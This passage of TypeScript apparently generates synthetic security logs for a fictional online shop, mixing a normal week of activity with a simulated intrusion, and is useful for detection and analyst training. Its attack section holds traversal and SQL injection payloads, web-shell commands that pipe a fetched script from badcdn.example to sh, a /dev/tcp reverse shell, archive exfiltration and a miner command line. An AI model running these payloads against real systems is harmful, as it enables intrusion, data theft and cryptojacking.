    host: BASTION,
    user: 'deploy',
    name: 'ansible-playbook',
    cmd: `/usr/bin/python3 /usr/bin/ansible-playbook -i inventory/prod.ini site.yml -e release=${release}`,
    exe: '/usr/bin/python3.12',
    parent: 'acme-deploy',
  });
  WEBS.forEach((h, i) => {
    sshd(book, { t: t + (20 + i * 15) * SEC, host: h, ip: BASTION.ip, user: 'deploy', ok: true, method: 'publickey' });
    sudo(book, { t: t + (25 + i * 15) * SEC, host: h, user: 'deploy', command: '/usr/bin/systemctl reload php8.2-fpm' });
  });
}

// ------------------------------------------------------------------------------------- nginx

const PRODUCTS = ['espresso-machine', 'pour-over-kettle', 'burr-grinder', 'french-press', 'cold-brew-jar', 'milk-frother', 'travel-mug', 'scale-pro'];
const SEARCHES = ['grinder', 'kettle', 'decaf', 'filters', 'gift+card', 'beans'];
const MISSES: Array<[string, number]> = [
  ['/favicon.ico', 404],
  ['/apple-touch-icon.png', 404],
  ['/products/aeropress-classic', 404],
  ['/products/moka-pot-3cup', 404],
  ['/account', 401],
  ['/api/cart', 401],
];
const ADMIN_PAGES = ['/admin/orders', '/admin/orders?status=pending', '/admin/products', '/admin/customers?page=2', '/admin/reports/sales'];

function pagePath(): string {
  const r = rand();
  if (r < 0.3) return '/';
  if (r < 0.6) return `/products/${pick(PRODUCTS)}`;
  if (r < 0.75) return `/products?category=${pick(['brewing', 'grinders', 'accessories'])}`;
  if (r < 0.85) return `/search?q=${pick(SEARCHES)}`;
  if (r < 0.92) return '/cart';
  return pick(['/static/app.3f9c2e.js', '/static/app.8d41aa.css', '/images/hero.webp']);
}

interface Hit {
  t: number;
  host: Host;
  ip: string;
  url: string;
  status: number;
  ua: string;
  method?: string;
  bytes?: number;
  referer?: string;
}

function nginx(book: Book, h: Hit): void {
  const method = h.method ?? 'GET';
  const bytes = h.bytes ?? (h.status === 304 ? 0 : h.status >= 300 ? int(150, 600) : int(2, 60) * 1024);
  book.add({
    t: h.t,
    source: 'nginx',
    service: 'acme-shop',
    host: h.host.name,
    message: `${h.ip} - - [${nginxTime(h.t)}] "${method} ${h.url} HTTP/1.1" ${h.status} ${bytes} "${h.referer ?? '-'}" "${h.ua}"`,
    level: h.status >= 500 ? 'error' : h.status >= 400 ? 'warn' : undefined,
    attributes: {
      http: { method, url: h.url, status_code: h.status, useragent: h.ua, host: SHOP, version: '1.1', request_id: hex(32), ...(h.referer ? { referer: h.referer } : {}) },
      network: { client: { ip: h.ip }, bytes_written: bytes },
      cloud: cloud(h.host),
    },
  });
}

function visit(book: Book, t: number, host = pick(WEBS)): void {
  const url = pagePath();
  const asset = url.startsWith('/static/') || url.startsWith('/images/');
  const status = asset && chance(0.4) ? 304 : 200;
  nginx(book, { t, host, ip: pick(visitors), url, status, ua: pick(VISITOR_UAS), referer: chance(0.5) ? `https://${SHOP}/` : undefined });
}

function miss(book: Book, t: number, host = pick(WEBS)): void {
  const [url, status] = pick(MISSES);
  nginx(book, { t, host, ip: pick(visitors), url, status, ua: pick(VISITOR_UAS) });
}

// ------------------------------------------------------------------------------------- Kubernetes and DNS

const STAFF_GROUPS = ['oidc:engineering', 'system:authenticated'];
const CI_GROUPS = ['ci:deployers', 'system:authenticated'];
const KUBECTL_MAC = 'kubectl/v1.31.2 (darwin/arm64) kubernetes/5864a46';
const KUBECTL_LINUX = 'kubectl/v1.31.2 (linux/amd64) kubernetes/5864a46';
const HELM = 'Helm/3.16.2';
const PODS = [
  { name: 'checkout-api-5b7c8d9f6-q4w7e', ns: 'checkout', app: 'checkout-api' },
  { name: 'payments-api-7c9d6b5f4-x2x9k', ns: 'payments', app: 'payments-api' },
  { name: 'search-api-84f6d7c9b-m3n8r', ns: 'search', app: 'search-api' },
];

interface KubeCall {
  t: number;
  user: string;
  groups: string[];
  ip: string;
  ua: string;
  verb: string;
  resource: string;
  namespace: string;
  name?: string;
  subresource?: string;
  apiGroup?: string;
  code?: number;
  query?: string;
}

function k8s(book: Book, k: KubeCall): void {
  const code = k.code ?? 200;
  const prefix = k.apiGroup ? `/apis/${k.apiGroup}/v1` : '/api/v1';
  const uri = `${prefix}/namespaces/${k.namespace}/${k.resource}${k.name ? `/${k.name}` : ''}${k.subresource ? `/${k.subresource}` : ''}${k.query ?? ''}`;
  const ci = k.groups[0] === 'ci:deployers';
  book.add({
    t: k.t,
    source: 'kubernetes.audit',
    service: 'kube-apiserver',
    tags: { kube_cluster_name: CLUSTER },
    message: `${k.verb} ${uri} by ${k.user}: ${code}`,
    level: code >= 400 ? 'warn' : undefined,
    attributes: {
      kind: 'Event',
      apiVersion: 'audit.k8s.io/v1',
      level: 'Metadata',
      auditID: uuid(),
      stage: 'ResponseComplete',
      requestURI: uri,
      verb: k.verb,
      user: { username: k.user, groups: k.groups },
      sourceIPs: [k.ip],
      userAgent: k.ua,
      objectRef: {
        resource: k.resource,
        namespace: k.namespace,
        ...(k.name ? { name: k.name } : {}),
        ...(k.subresource ? { subresource: k.subresource } : {}),
        ...(k.apiGroup ? { apiGroup: k.apiGroup } : {}),
        apiVersion: 'v1',
      },
      responseStatus: { metadata: {}, code },
      requestReceivedTimestamp: iso(k.t),
      stageTimestamp: iso(k.t + int(5, 40)),
      annotations: {
        'authorization.k8s.io/decision': 'allow',
        'authorization.k8s.io/reason': `RBAC: allowed by ClusterRoleBinding "${ci ? 'ci-deployers' : 'engineering'}" of ClusterRole "${ci ? 'deployer' : 'engineer'}" to Group "${k.groups[0]}"`,
      },
    },
  });
}

function k8sRead(book: Book, t: number, s: Staff): void {
  const pod = pick(PODS);
  const base = { t, user: s.login, groups: STAFF_GROUPS, ip: s.ip, ua: s === ALAN ? KUBECTL_LINUX : KUBECTL_MAC, namespace: pod.ns };
  const kind = int(0, 2);
  if (kind === 0) k8s(book, { ...base, verb: 'list', resource: 'pods' });
  else if (kind === 1) k8s(book, { ...base, verb: 'get', resource: 'pods', name: pod.name, subresource: 'log' });
  else k8s(book, { ...base, verb: 'list', resource: 'deployments', apiGroup: 'apps' });
}

/** Helm reads the last two releases of a chart, then patches its deployment. */
function helmRelease(book: Book, t: number): void {
  const pod = pick(PODS);
  const rev = int(40, 90);
  const base = { user: 'ci-deployer', groups: CI_GROUPS, ip: CI_RUNNER, ua: HELM, namespace: pod.ns };
  k8s(book, { ...base, t, verb: 'get', resource: 'secrets', name: `sh.helm.release.v1.${pod.app}.v${rev}` });
  k8s(book, { ...base, t: t + 1500, verb: 'get', resource: 'secrets', name: `sh.helm.release.v1.${pod.app}.v${rev - 1}` });
  k8s(book, { ...base, t: t + 6 * SEC, verb: 'patch', resource: 'deployments', apiGroup: 'apps', name: pod.app });
}

const DNS_NAMES: Record<Host['role'], string[]> = {
  bastion: ['security.ubuntu.com', 'sts.us-east-1.amazonaws.com', 'api.github.com'],
  web: ['api.stripe.com', 'db.prod.acme.internal', 'cache.prod.acme.internal', 'acme-shop-assets.s3.us-east-1.amazonaws.com'],
  batch: ['sqs.us-east-1.amazonaws.com', 'db.prod.acme.internal', 'api.stripe.com'],
};

/** A Route 53 Resolver query log. */
function dns(book: Book, t: number, host: Host, name: string): void {
  book.add({
    t,
    source: 'route53',
    service: 'route53-resolver',
    host: host.name,
    message: `${host.ip} A ${name} NOERROR`,
    attributes: {
      dns: { question: { name, type: 'A', class: 'IN' }, rcode: 'NOERROR' },
      network: { client: { ip: host.ip } },
      srcids: { instance: host.instance },
    },
  });
}

// ------------------------------------------------------------------------------------- a normal week

const H1_AGO = 5 * DAY + 3 * HOUR;
const H2_AGO = 4 * DAY + 6 * HOUR;
const H3_AGO = 3 * DAY + 20 * HOUR;
const H4_AGO = 3 * DAY + 2 * HOUR;
const H5_AGO = 2 * DAY + 5 * HOUR;
const H6_AGO = 2 * DAY + HOUR;
const H7_AGO = 20 * HOUR;

const weekday = (day: number) => {
  const d = new Date(day).getUTCDay();
  return d >= 1 && d <= 5;
};

function baseline(book: Book, now: number): void {
  const start = now - 6 * DAY;
  const firstDay = Math.floor(start / DAY) * DAY;
  const h2 = now - H2_AGO;
  // Keep Grace's pushes away from her MFA incident, and Katherine quiet before the takeover.
  const quiet = (s: Staff, t: number) => (s === GRACE && Math.abs(t - h2) < HOUR) || (s === KATHERINE && t > now - 75 * MIN);

  // Okta: two sign-ins a working day; Grace and Katherine open the AWS console most mornings.
  for (let day = firstDay; day < now; day += DAY) {
    const workday = weekday(day);
    for (const s of STAFF) {
      if (!workday && !chance(0.15)) continue;
      const midnight = day - s.tz * HOUR;
      for (const [from, to] of [
        [8, 10],
        [13, 15],
      ]) {
        const t = midnight + (from + rand() * (to - from)) * HOUR;
        if (t < start || t > now - 10 * MIN || quiet(s, t)) continue;
        const aws = workday && from === 8 && (s === GRACE || s === KATHERINE);
        oktaSignIn(book, s, t, { failFirst: chance(0.05), apps: aws ? [...sample(SSO_APPS, int(1, 2)), AWS_APP] : undefined });
        if (aws) consoleSession(book, { t: t + int(2, 4) * MIN, person: s, role: 'AcmeEngineer', deniedListRoles: s === GRACE && chance(0.1) });
      }
    }
  }
  // Katherine at her desk in Chicago, just over an hour ago.
  oktaSignIn(book, KATHERINE, now - 70 * MIN, { apps: ['Slack', 'Jira Software Cloud'] });

  // Linux: releases every ~4 hours, admins on the bastion, nightly backups and background SSH noise.
  for (let t = start + int(10, 60) * MIN; t < now - 15 * MIN; t += 4 * HOUR + int(-30, 30) * MIN) deploy(book, t);
  for (let day = firstDay; day < now; day += DAY) {
    const n = Math.round((day - firstDay) / DAY);
    const ada = day + (9 + rand() * 7) * HOUR;
    if (weekday(day) && ada > start && ada < now - 80 * MIN) {
      sshd(book, { t: ada, host: BASTION, ip: ADA.ip, user: 'ada', ok: true, method: 'publickey' });
      sudo(book, { t: ada + int(30, 90) * SEC, host: BASTION, user: 'ada', command: '/usr/bin/apt-get install --only-upgrade -y openssl libssl3' });
    }
    const grace = day + (14 + rand() * 6) * HOUR;
    if (n % 2 === 0 && grace > start && grace < now - 80 * MIN) {
      sshd(book, { t: grace, host: BASTION, ip: GRACE.ip, user: 'grace', ok: true, method: 'publickey' });
      sudo(book, { t: grace + int(20, 60) * SEC, host: BASTION, user: 'grace', command: '/usr/bin/journalctl -u acme-deploy --since -2h' });
    }
    const backup = day + 2 * HOUR + 15 * MIN;
    if (backup > start && backup < now - 5 * MIN) {
      sudo(book, { t: backup, host: BASTION, user: 'ubuntu', command: '/usr/local/bin/backup-etc.sh', tty: 'unknown', pwd: '/home/ubuntu' });
    }
  }
  for (let t = start + rand() * 5 * HOUR; t < now - 70 * MIN; t += 5 * HOUR + int(-60, 60) * MIN) {
    const ip = pick(NOISE);
    for (let i = int(3, 8); i > 0; i--) sshd(book, { t: t + i * int(2, 9) * SEC, host: BASTION, ip, user: pick(BOT_USERS), ok: false });
  }
  for (const h of HOSTS) {
    for (let t = start + rand() * 2 * HOUR; t < now - 2 * MIN; t += 2 * HOUR + int(-20, 20) * MIN) job(book, t, h);
  }

  // CloudTrail: GitHub Actions deploys, and finance's month-end report.
  for (let t = start + int(20, 120) * MIN; t < now - 5 * MIN; t += 3 * HOUR + int(-40, 40) * MIN) githubDeploy(book, t);
  legacyReport(book, now - 5 * DAY + int(0, 60) * MIN);

  // nginx: a day of storefront traffic (the 4xx and exfiltration baselines), office staff in the admin.
  for (let b = Math.floor((now - 25 * HOUR) / (10 * MIN)) * 10 * MIN; b < now; b += 10 * MIN) {
    const hour = new Date(b).getUTCHours();
    const at = () => b + rand() * 10 * MIN;
    for (const h of WEBS) {
      for (let i = int(5, 9); i > 0; i--) {
        const t = at();
        if (t < now - 20 * SEC) visit(book, t, h);
      }
      for (let i = int(1, 3); i > 0; i--) {
        const t = at();
        if (t < now - 20 * SEC) miss(book, t, h);
      }
      const t = at();
      if (hour >= 15 && hour < 23 && chance(0.35) && t < now - 20 * SEC) {
        nginx(book, { t, host: h, ip: OFFICE, url: pick(ADMIN_PAGES), status: 200, ua: UA.winEdge.raw, referer: `https://${SHOP}/admin` });
      }
    }
  }

  // Kubernetes: engineers read pods and logs during their working day; CI releases with Helm.
  for (let day = firstDay; day < now; day += DAY) {
    if (!weekday(day)) continue;
    for (const s of [ALAN, GRACE]) {
      for (let hour = 9; hour < 17; hour++) {
        if (!chance(0.6)) continue;
        const t0 = day - s.tz * HOUR + (hour + rand()) * HOUR;
        for (let i = int(1, 3); i > 0; i--) {
          const t = t0 + i * int(5, 40) * SEC;
          if (t > start && t < now - MIN) k8sRead(book, t, s);
        }
      }
    }
  }
  for (let t = start + int(5, 60) * MIN; t < now - 5 * MIN; t += 2 * HOUR + int(-10, 10) * MIN) helmRelease(book, t);

  // DNS.
  for (const h of HOSTS) {
    for (let t = start + rand() * 90 * MIN; t < now - MIN; t += 90 * MIN + int(-15, 15) * MIN) {
      for (let i = int(1, 2); i > 0; i--) dns(book, t + i * int(1, 30) * SEC, h, pick(DNS_NAMES[h.role]));
    }
  }
}

// ------------------------------------------------------------------------------------- the attack

const DISCOVERY = [
  'backup', 'old', 'test', 'dev', 'staging', 'api/v1', 'api/v2', 'config', 'db', 'database', 'logs', 'tmp', 'private', 'secret',
  'internal', 'debug', 'console', 'portal', 'login', 'register', 'users', 'members', 'files', 'downloads', 'assets', 'vendor',
  '.git/HEAD', '.env', '.svn/entries', '.DS_Store', 'server-status', 'robots.txt', 'sitemap.xml', 'wp-login', 'cgi-bin', 'phpinfo',
  'storage', 'export', 'reports', 'invoices',
];
const ADMIN_PROBES: Array<[string, number]> = [
  ['/admin', 302],
  ['/admin/', 302],
  ['/admin/login', 401],
  ['/admin/config', 403],
  ['/admin/users', 401],
  ['/admin/backup', 403],
  ['/admin/.env', 403],
  ['/admin/api', 401],
  ['/admin/dashboard', 401],
  ['/administrator', 302],
  ['/admin.bak', 403],
  ['/admin/settings', 401],
];
const TRAVERSALS = [
  '/static/../../../../etc/passwd',
  '/images/..%2f..%2f..%2fetc%2fpasswd',
  '/download?file=../../../../etc/passwd',
  '/download?file=..%2f..%2f..%2f..%2fetc%2fshadow',
  '/%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  '/cgi-bin/../../../../bin/sh',
  '/static/..%2f..%2f..%2fwindows%2fwin.ini',
  '/assets/../../../../proc/self/environ',
];
const SQLI = [
  "1' UNION ALL SELECT NULL,NULL,NULL-- -",
  '1 UNION ALL SELECT table_name,NULL FROM information_schema.tables-- -',
  "1' AND 1234=(SELECT 1234 FROM PG_SLEEP(5))-- -",
  "1') UNION ALL SELECT NULL,version(),NULL-- -",
  '1 AND 5281=(SELECT 5281 FROM PG_SLEEP(5))',
  "1 UNION ALL SELECT column_name,NULL FROM information_schema.columns WHERE table_name='customers'-- -",
  "1' UNION ALL SELECT email,password_hash FROM customers-- -",
];
const SQLI_MISSES = ["brewing' AND 7351=7351 AND 'abc'='abc", 'brewing" ORDER BY 1-- -', "kettle' AND 2087=2087-- -"];
const SHELL = '/uploads/avatars/a7f3c9e1.php';
const REVERSE_SHELL = `bash -i >& /dev/tcp/${C2}/4444 0>&1`;
const WALLET = `4${idOf('acme-miner-wallet', 94, BASE58)}`;

function attack(book: Book, now: number): void {
  const at = (minutes: number) => now + minutes * MIN;

  // SSH: a botnet guesses ubuntu's password on the bastion, then makes itself at home.
  for (let i = 0; i < 140; i++) sshd(book, { t: at(-50) + (i / 140) * 7 * MIN + int(0, 2000), host: BASTION, ip: SSH_BOT, user: pick(BOT_USERS), ok: false });
  sshd(book, { t: at(-43), host: BASTION, ip: SSH_BOT, user: 'ubuntu', ok: true });
  sudo(book, { t: at(-42.5), host: BASTION, user: 'ubuntu', command: '/usr/sbin/useradd -m -s /bin/bash -G sudo sysupdate', pwd: '/home/ubuntu' });
  sudo(book, { t: at(-42), host: BASTION, user: 'ubuntu', command: '/usr/bin/tee /home/sysupdate/.ssh/authorized_keys', pwd: '/home/ubuntu' });
  auditFile(book, { t: at(-41.8), host: BASTION, user: 'root', path: '/home/sysupdate/.ssh/authorized_keys', process: 'tee' });
  sshd(book, { t: at(-41), host: BASTION, ip: SSH_BOT, user: 'sysupdate', ok: true, method: 'publickey' });
  sudo(book, { t: at(-40.7), host: BASTION, user: 'sysupdate', command: '/bin/bash', pwd: '/home/sysupdate' });

  // Okta: password spraying, then Katherine's password, then push after push until she approves one.
  SPRAY_TARGETS.forEach((who, i) => {
    okta(book, {
      t: at(-47) + (i * 3 * MIN) / SPRAY_TARGETS.length + int(0, 3000),
      who,
      ip: ATTACKER,
      ua: UA.python,
      type: 'user.session.start',
      display: 'User login to Okta',
      result: 'FAILURE',
      reason: typeof who === 'string' ? 'VERIFICATION_ERROR' : 'INVALID_CREDENTIALS',
    });
  });
  const kali = { who: KATHERINE, ip: ATTACKER, ua: UA.kali };
  for (let i = 0; i < 5; i++) {
    okta(book, { ...kali, t: at(-38) + i * 40 * SEC, type: 'user.session.start', display: 'User login to Okta', result: 'FAILURE', reason: 'INVALID_CREDENTIALS' });
  }
  const session = oktaSession();
  okta(book, { ...kali, t: at(-34), type: 'user.session.start', display: 'User login to Okta', result: 'SUCCESS', session });
  for (let i = 0; i < 9; i++) {
    const t = at(-34) + 15 * SEC + i * 52 * SEC;
    okta(book, { ...kali, t, type: 'system.push.send_factor_verify_push', display: 'Push notification sent for verification', result: 'SUCCESS', session });
    if (i < 8) {
      okta(book, {
        ...kali,
        t: t + 20 * SEC,
        type: 'user.mfa.okta_verify.deny_push',
        display: 'User rejected Okta push verify',
        result: 'FAILURE',
        reason: 'User rejected Okta push verify',
        session,
      });
    }
  }
  okta(book, { ...kali, t: at(-26), type: 'user.authentication.auth_via_mfa', display: 'Authentication of user via MFA', result: 'SUCCESS', session, debug: { factor: 'OKTA_VERIFY_PUSH' } });
  okta(book, { ...kali, t: at(-25.8), type: 'user.authentication.sso', display: 'User single sign on to app', result: 'SUCCESS', session, target: [appTarget(AWS_APP)] });

  // AWS: guessing reporting-legacy's console password.
  const legacyLogin = (t: number, ok: boolean) =>
    trail(book, {
      t,
      who: LEGACY,
      source: 'signin',
      name: 'ConsoleLogin',
      ip: ATTACKER,
      ua: UA.kali.raw,
      type: 'AwsConsoleSignIn',
      readOnly: false,
      resp: { ConsoleLogin: ok ? 'Success' : 'Failure' },
      extra: { ...(ok ? {} : { errorMessage: 'Failed authentication' }), additionalEventData: { LoginTo: CONSOLE_URL, MobileVersion: 'No', MFAUsed: 'No' } },
    });
  for (const m of [-46, -45.2, -44.4]) legacyLogin(at(m), false);
  legacyLogin(at(-43.8), true);
  trail(book, { t: at(-43.2), who: LEGACY, source: 's3', name: 'ListBuckets', ip: ATTACKER, ua: CONSOLE_UA });
  trail(book, { t: at(-42.9), who: LEGACY, source: 'athena', name: 'ListWorkGroups', ip: ATTACKER, ua: CONSOLE_UA });

  // AWS as Katherine: explore, hit AccessDenied everywhere, then come back as AcmeAdmin.
  const email = KATHERINE.login;
  const kath = consoleSession(book, { t: at(-25.5), person: KATHERINE, role: 'AcmeEngineer', ip: ATTACKER, ua: UA.kali.raw, reads: 0 });
  trail(book, { t: at(-25), who: kath, source: 'sts', name: 'GetCallerIdentity', ip: ATTACKER, ua: cli('sts.get-caller-identity'), readOnly: true, email });
  const probes: Array<[string, string, string, string | null]> = [
    ['iam', 'ListUsers', 'iam.list-users', 'AccessDenied'],
    ['ec2', 'DescribeInstances', 'ec2.describe-instances', null],
    ['iam', 'ListRoles', 'iam.list-roles', 'AccessDenied'],
    ['iam', 'GetAccountAuthorizationDetails', 'iam.get-account-authorization-details', 'AccessDenied'],
    ['organizations', 'DescribeOrganization', 'organizations.describe-organization', 'AccessDeniedException'],
    ['organizations', 'ListAccounts', 'organizations.list-accounts', 'AccessDeniedException'],
    ['iam', 'ListAccessKeys', 'iam.list-access-keys', 'AccessDenied'],
    ['s3', 'ListBuckets', 's3.ls', null],
    ['s3', 'GetBucketPolicy', 's3api.get-bucket-policy', 'AccessDenied'],
    ['secretsmanager', 'ListSecrets', 'secretsmanager.list-secrets', 'AccessDeniedException'],
    ['secretsmanager', 'GetSecretValue', 'secretsmanager.get-secret-value', 'AccessDeniedException'],
    ['kms', 'ListKeys', 'kms.list-keys', 'AccessDeniedException'],
    ['iam', 'ListAttachedRolePolicies', 'iam.list-attached-role-policies', 'AccessDenied'],
    ['guardduty', 'ListDetectors', 'guardduty.list-detectors', 'AccessDeniedException'],
    ['cloudtrail', 'DescribeTrails', 'cloudtrail.describe-trails', 'AccessDeniedException'],
  ];
  probes.forEach(([source, name, cmd, code], i) => {
    const regional = source !== 'iam' && source !== 'organizations' && source !== 's3';
    const resource = `arn:aws:${source}:${regional ? REGION : ''}:${source === 's3' ? '' : ACCOUNT}:*`;
    trail(book, {
      t: at(-24.8) + (i * 2.8 * MIN) / probes.length,
      who: kath,
      source,
      name,
      ip: ATTACKER,
      ua: cli(cmd),
      email,
      ...(code ? { error: deny(code, kath.arn, `${source}:${name}`, resource) } : {}),
    });
  });
  const admin = consoleSession(book, { t: at(-21.5), person: KATHERINE, role: 'AcmeAdmin', ip: ATTACKER, ua: UA.kali.raw, reads: 0 });
  const backdoor = 'svc-backup-sync';
  const userArn = `arn:aws:iam::${ACCOUNT}:user/${backdoor}`;
  trail(book, {
    t: at(-20.5),
    who: admin,
    source: 'iam',
    name: 'CreateUser',
    ip: ATTACKER,
    ua: cli('iam.create-user'),
    email,
    req: { userName: backdoor },
    resp: { user: { path: '/', userName: backdoor, userId: `AIDA${idOf(backdoor, 16, UPPER)}`, arn: userArn, createDate: awsTime(at(-20.5)) } },
  });
  trail(book, {
    t: at(-20.2),
    who: admin,
    source: 'iam',
    name: 'CreateAccessKey',
    ip: ATTACKER,
    ua: cli('iam.create-access-key'),
    email,
    req: { userName: backdoor },
    resp: { accessKey: { userName: backdoor, accessKeyId: `AKIA${idOf(`${backdoor}/key`, 16, UPPER)}`, status: 'Active', createDate: awsTime(at(-20.2)) } },
  });
  trail(book, {
    t: at(-19.8),
    who: admin,
    source: 'iam',
    name: 'AttachUserPolicy',
    ip: ATTACKER,
    ua: cli('iam.attach-user-policy'),
    email,
    req: { userName: backdoor, policyArn: 'arn:aws:iam::aws:policy/AdministratorAccess' },
  });
  trail(book, {
    t: at(-19),
    who: admin,
    source: 'ec2',
    name: 'AuthorizeSecurityGroupIngress',
    ip: ATTACKER,
    ua: cli('ec2.authorize-security-group-ingress'),
    email,
    req: {
      groupId: 'sg-0a7b8c9d0e1f23456',
      ipPermissions: { items: [{ ipProtocol: 'tcp', fromPort: 22, toPort: 22, groups: {}, ipRanges: { items: [{ cidrIp: '0.0.0.0/0' }] }, ipv6Ranges: {}, prefixListIds: {} }] },
    },
    resp: { requestId: uuid(), _return: true, securityGroupRuleSet: { items: [{ groupId: 'sg-0a7b8c9d0e1f23456', securityGroupRuleId: `sgr-${hex(17)}` }] } },
  });
  trail(book, { t: at(-18), who: admin, source: 'cloudtrail', name: 'StopLogging', ip: ATTACKER, ua: cli('cloudtrail.stop-logging'), email, req: { name: TRAIL_ARN } });

  // Kubernetes: Alan looks into payments (unrelated, and fine).
  const alan = { user: ALAN.login, groups: STAFF_GROUPS, ip: ALAN.ip, ua: KUBECTL_LINUX, namespace: 'payments' };
  k8s(book, { ...alan, t: at(-28.4), verb: 'list', resource: 'pods' });
  k8s(book, {
    ...alan,
    t: at(-28),
    verb: 'create',
    resource: 'pods',
    name: PODS[1].name,
    subresource: 'exec',
    code: 101,
    query: '?command=sh&container=payments-api&stdin=true&stdout=true&tty=true',
  });

  // The storefront, in step with 15-minute buckets so the exfiltration lands in a complete one.
  const e = Math.floor((now - 40 * SEC) / (15 * MIN)) * 15 * MIN - 45 * SEC;
  const web = (minutes: number) => e + minutes * MIN;
  const discovery = DISCOVERY.flatMap((w) => [`/${w}`, `/${w}.zip`, `/${w}.bak`]).slice(0, 108);
  const scan: Array<[string, number]> = [
    ...discovery.map((p): [string, number] => [p, 404]),
    ['/uploads', 301],
    ['/uploads/', 403],
    ...ADMIN_PROBES,
    ...TRAVERSALS.map((p): [string, number] => [p, p.includes('download') ? 400 : 404]),
  ];
  sample(scan, scan.length).forEach(([url, status], i) => {
    nginx(book, { t: web(-14) + (i * 3 * MIN) / scan.length, host: pick(WEBS), ip: WEB_ATTACKER, url, status, ua: GOBUSTER });
  });
  for (let i = 0; i < 140; i++) {
    const payload = chance(0.9) ? pick(SQLI) : pick(SQLI_MISSES);
    const url = chance(0.6) ? `/products?category=${encodeURIComponent(payload)}` : `/search?q=${encodeURIComponent(payload)}`;
    const status = chance(0.12) ? 500 : 200;
    nginx(book, { t: web(-11) + (i * 5 * MIN) / 140 + int(0, 900), host: pick(WEBS), ip: WEB_ATTACKER, url, status, ua: SQLMAP, bytes: status === 500 ? int(300, 900) : int(4, 40) * 1024 });
  }
  nginx(book, { t: web(-5.5), host: WEB2, ip: WEB_ATTACKER, method: 'POST', url: '/account/avatar', status: 200, ua: CURL, bytes: 412 });
  const shell = (minutes: number, cmd: string, host = WEB2, status = 200, bytes?: number) =>
    nginx(book, { t: web(minutes), host, ip: WEB_ATTACKER, url: `${SHELL}?cmd=${encodeURIComponent(cmd)}`, status, ua: CURL, bytes });
  shell(-4, 'id', WEB2, 200, 54);
  shell(-3.9, 'uname -a', WEB2, 200, 118);
  shell(-3.8, 'cat /etc/passwd', WEB2, 200, 1734);
  shell(-3.62, 'curl -s http://badcdn.example/x.sh | sh', WEB2, 200, 0);
  shell(-3.25, `bash -c "${REVERSE_SHELL}"`, WEB2, 200, 0);
  shell(-1.5, 'id', WEB1, 404);
  shell(-1, 'id', WEB3, 404);
  shell(-0.3, 'ls -la /var/www/acme-shop/storage', WEB2, 200, 2210);
  shell(0, 'tar czf - /var/www/acme-shop/storage | base64', WEB2, 200, 268_435_456);

  const www = { host: WEB2, user: 'www-data' };
  proc(book, { ...www, t: web(-3.6), name: 'sh', cmd: 'sh -c curl -s http://badcdn.example/x.sh | sh', exe: '/usr/bin/dash', parent: 'php-fpm8.2' });
  proc(book, { ...www, t: web(-3.5), name: 'curl', cmd: 'curl -s http://badcdn.example/x.sh', exe: '/usr/bin/curl', parent: 'sh' });
  proc(book, { ...www, t: web(-3.2), name: 'bash', cmd: REVERSE_SHELL, exe: '/usr/bin/bash', parent: 'sh', dest: [C2, 4444] });
  proc(book, {
    ...www,
    t: web(-2.5),
    name: 'xmrig',
    cmd: `/tmp/.X11-unix/xmrig -o stratum+tcp://${C2}:3333 -u ${WALLET} -p web-2 --donate-level 1 -B`,
    exe: '/tmp/.X11-unix/xmrig',
    parent: 'bash',
    dest: [C2, 3333],
  });
  dns(book, web(-3.55), WEB2, 'badcdn.example');
}

// ------------------------------------------------------------------------------------- earlier this week

interface Step {
  /** After the incident (ms). */
  at: number;
  who: PersonKey;
  patch: SignalPatch;
  /** Assign the signal to whoever takes the step. */
  assign?: boolean;
}

interface Incident {
  rule: string;
  /** When it happened (the end of its logs). */
  t: number;
  steps: Step[];
}

const PENTEST_PATHS = [
  '/.git/config', '/.env', '/server-status', '/actuator/env', '/actuator/health', '/api/swagger.json', '/swagger-ui.html', '/v2/api-docs',
  '/.well-known/security.txt', '/config.json', '/debug/vars', '/graphql', '/console', '/.DS_Store', '/backup.zip', '/web.config',
  '/.htaccess', '/crossdomain.xml', '/jolokia/list', '/metrics', '/telescope/requests', '/_profiler', '/elmah.axd', '/trace.axd',
  '/.aws/credentials', '/docker-compose.yml', '/.vscode/sftp.json', '/storage/logs/laravel.log', '/api/v1/users', '/cgi-bin/test.cgi',
  '/solr/admin/info/system', '/wp-json/wp/v2/users', '/xmlrpc', '/.npmrc',
];
const PENTEST_TRAVERSALS = [
  '/static/../../../../etc/passwd',
  '/download?file=../../../../etc/passwd',
  '/..%2f..%2f..%2fetc%2fpasswd',
  '/assets/%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  '/images/../../../../windows/win.ini',
  '/index?page=../../../etc/passwd',
];

function historic(book: Book, now: number): Incident[] {
  // H1: Redline Security's authorised pentest (SEC-412).
  const t1 = now - H1_AGO;
  PENTEST_PATHS.forEach((url, i) => {
    nginx(book, { t: t1 - 5 * MIN + i * 7 * SEC, host: pick(WEBS), ip: PENTEST, url, status: url === '/actuator/health' ? 401 : 404, ua: NUCLEI });
  });
  PENTEST_TRAVERSALS.forEach((url, i) => {
    nginx(book, { t: t1 - MIN + i * 9 * SEC, host: pick(WEBS), ip: PENTEST, url, status: url.includes('?') ? 400 : 404, ua: NUCLEI });
  });

  // H2: Grace's new phone; Okta Verify still on the old one.
  const t2 = now - H2_AGO;
  const graceSession = oktaSession();
  const grace = { who: GRACE, ip: GRACE.ip, ua: GRACE.ua, session: graceSession };
  okta(book, { ...grace, t: t2 - 5 * MIN, type: 'user.session.start', display: 'User login to Okta', result: 'SUCCESS' });
  for (let i = 0; i < 4; i++) {
    const t = t2 - 5 * MIN + 10 * SEC + i * 65 * SEC;
    okta(book, { ...grace, t, type: 'system.push.send_factor_verify_push', display: 'Push notification sent for verification', result: 'SUCCESS' });
    if (i < 3) {
      okta(book, { ...grace, t: t + 25 * SEC, type: 'user.mfa.okta_verify.deny_push', display: 'User rejected Okta push verify', result: 'FAILURE', reason: 'User rejected Okta push verify' });
    }
  }
  okta(book, { ...grace, t: t2, type: 'user.authentication.auth_via_mfa', display: 'Authentication of user via MFA', result: 'SUCCESS', debug: { factor: 'OKTA_VERIFY_PUSH' } });

  // H3: an SSH brute force against the bastion, blocked at the NACL.
  const t3 = now - H3_AGO;
  for (let i = 0; i < 60; i++) sshd(book, { t: t3 - 5 * MIN + i * 5 * SEC, host: BASTION, ip: H3_BOT, user: pick(BOT_USERS), ok: false });

  // H4: Katherine opens HTTPS to the world on the storefront load balancer (CHG-2291).
  const t4 = now - H4_AGO;
